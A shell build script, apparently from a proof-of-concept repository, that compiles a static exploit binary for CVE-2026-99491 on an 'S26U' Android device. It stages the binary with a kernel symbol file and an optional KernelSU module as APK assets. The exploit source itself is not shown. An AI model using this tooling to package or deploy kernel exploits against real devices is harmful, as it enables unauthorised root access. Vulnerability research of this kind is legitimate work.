#!/bin/sh
# Prepare/build the CVE-2026-99491 S26U app payload.
#
# This app is a source-adapted copy of the 98260 app. It packages:
#   - s26u_99491 (static exploit binary)
#   - run.sh
#   - ko-syms.txt
#   - ksu_module.bin (optional bundled fallback module; normally the KO is
#                     extracted from the selected manager's ksud at run time)
#
# Usage:
#   sh poc/99491/app/build_apk.sh
#
# Notes:
# - Requires Android NDK r31 clang for the binary (CC override supported).
# - The optional bundled fallback module lives in poc/99491/assets/ksu_module.bin.
# - Full APK packaging requires the Android/Gradle toolchain used by app/ (not run here).
set -eu

APP=$(cd "$(dirname "$0")" && pwd)
POC=$(cd "$APP/.." && pwd)
ROOT=$(cd "$POC/../.." && pwd)
CC=${CC:-/opt/android-ndk-r27d/toolchains/llvm/prebuilt/linux-arm64/bin/aarch64-linux-android30-clang}

mkdir -p "$APP/assets"

# Build exploit binary into app assets.
TMP=$(mktemp -d)
trap 'rm -rf "$TMP"' EXIT
CFLAGS="-O2 -static -Wall -Wextra -Wno-unused-parameter -Wno-unused-function"
"$CC" $CFLAGS -c "$POC/src/exp.c" -o "$TMP/exp.o"
"$CC" $CFLAGS -c "$POC/src/hold.c" -o "$TMP/hold.o"
"$CC" $CFLAGS -c "$POC/src/endgame_s26u.c" -o "$TMP/endgame.o"
"$CC" $CFLAGS -Dmain=ko_patch_cli -c "$POC/native/ko_patch.c" -o "$TMP/ko_patch.o"
"$CC" -O2 -static -s -o "$APP/assets/s26u_99491" "$TMP/exp.o" "$TMP/hold.o" "$TMP/endgame.o" "$TMP/ko_patch.o"
echo "built: $APP/assets/s26u_99491"

# Copy the optional bundled fallback module into the APK asset name.
# Not required: the binary extracts the selected manager's KO from its
# ksud at run time and only uses this file if extraction fails.
MOD="$POC/assets/ksu_module.bin"
if [ -f "$MOD" ]; then
  cp -f "$MOD" "$APP/assets/ksu_module.bin"
  echo "staged fallback module: $APP/assets/ksu_module.bin"
else
  echo "WARNING: no bundled fallback module at $MOD; APK will rely on extracting the KO from the selected manager" >&2
  rm -f "$APP/assets/ksu_module.bin"
fi

cp -f "$POC/assets/ko-syms.txt" "$APP/assets/ko-syms.txt"
echo "App payload assets ready in $APP/assets"
echo "To package APK, use the repo's Android Gradle toolchain (see app/build_apk.sh) with this app source." 
